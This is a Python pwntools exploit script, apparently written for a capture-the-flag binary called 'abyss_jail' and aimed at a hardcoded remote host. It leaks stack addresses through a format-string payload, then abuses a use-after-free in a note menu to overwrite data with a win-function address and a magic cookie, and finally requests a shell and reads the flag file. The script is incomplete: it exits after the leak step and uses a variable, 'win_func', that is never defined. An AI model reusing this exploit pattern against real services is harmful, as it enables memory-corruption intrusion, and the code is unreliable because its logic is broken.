#!/usr/bin/env python3
from pwn import *

# Setup
exe = './abyss_jail'
elf = context.binary = ELF(exe, checksec=False)
context.log_level = 'info'

host = '178.128.24.96'
port = 342

def start():
    if args.REMOTE:
        return remote(host, port)
    else:
        # Jika ingin test lokal tanpa error isatty, gunakan PTY
        return process(exe, stdin=process.PTY, stdout=process.PTY)

io = start()

# =========================================================
#             STEP 1: RECON REMOTE STACK
# =========================================================
log.info("Step 1: Leaking Stack Remote...")
# Kita tembak 40 %p agar kelihatan semua isinya
io.sendlineafter(b"nickname:\n", b".".join([b"%p"] * 40))
io.recvuntil(b"hello,\n")

leak_data = io.recvline().decode().strip().split('.')

print("\n--- HASIL DUMP STACK REMOTE ---")
for i, val in enumerate(leak_data):
    # Highlight jika itu kemungkinan alamat PIE (0x5... atau 0x6...)
    if val.startswith('0x5') or val.startswith('0x6'):
        print(f"[{i+1}] \033[92m{val}\033[0m <--- POTENSI PIE LEAK")
    else:
        print(f"[{i+1}] {val}")
print("-------------------------------\n")

# Kita stop script di sini dulu agar tidak error ke bawah
io.close()
exit()
# =========================================================
#             STEP 2: HEAP OVERFLOW
# =========================================================
log.info("Step 2: Triggering Overflow...")

def add_note(idx, content):
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"content:", content)

def delete_note(idx):
    io.sendlineafter(b"> ", b"3")
    io.sendlineafter(b"index:", str(idx).encode())

def edit_note(idx, content):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"new content:", content)

add_note(0, b"nakamura")
delete_note(0)

# The True Cookie
cookie = 0x1337c0defeedbabe
payload = b"A" * 64
payload += p64(win_func)
payload += p64(cookie)

edit_note(0, payload)

# =========================================================
#             STEP 3: TRIGGER WIN
# =========================================================
log.info("Step 3: Executing win()...")
io.sendlineafter(b"> ", b"4")
io.sendlineafter(b"index:", b"0")

# Langsung berikan perintah shell jika isatty lolos
io.sendline(b"cat flag.txt") 
io.interactive()
